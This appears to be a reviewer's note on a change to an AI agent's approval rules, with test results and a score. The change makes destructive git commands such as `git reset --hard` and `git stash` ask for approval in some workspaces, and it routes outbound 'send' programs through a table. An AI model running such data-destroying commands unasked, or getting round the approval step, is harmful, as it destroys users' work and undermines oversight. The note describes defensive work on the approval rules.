- Read by me: the diff since `21e39d25c9b` (`instructions.py` 557 lines, `send_roads.py` 104, `git_index.py` 176); `git diff --stat main...` 11 files, all in scope; no key; no test deleted or skipped. One kept expectation changed, as the builder declared: where git tracks no instruction file, `git reset --hard` and `git stash` now ask in a Workspace that holds one.
- After the merge on `main`: `test_tool_lines` and `test_import_cycles` 525 passed, 1 skipped; `VERSION` 187; the engine check printed nothing.
- Not run by me: the builder's count (its claim: no ordinary line of 100 differs; newly asking 12, 9, 30, 30 in the four places), the real app, hosted (billing lock), the whole suite.

**Score:** done-when 2, scope 2, checks 1 (two send-backs and a step-in on the percent rule), proof 1 (no real app), strategic 2 (the send table is data in `send_roads.py`; `outside.py` did not grow), record 2.

**The two questions.** Today's problem: solved for the named sends and git rewrites. The next change: easier, a new send program is one row in `send_roads.py`, a new git verb one row in `_GIT_PUTS_BACK`.
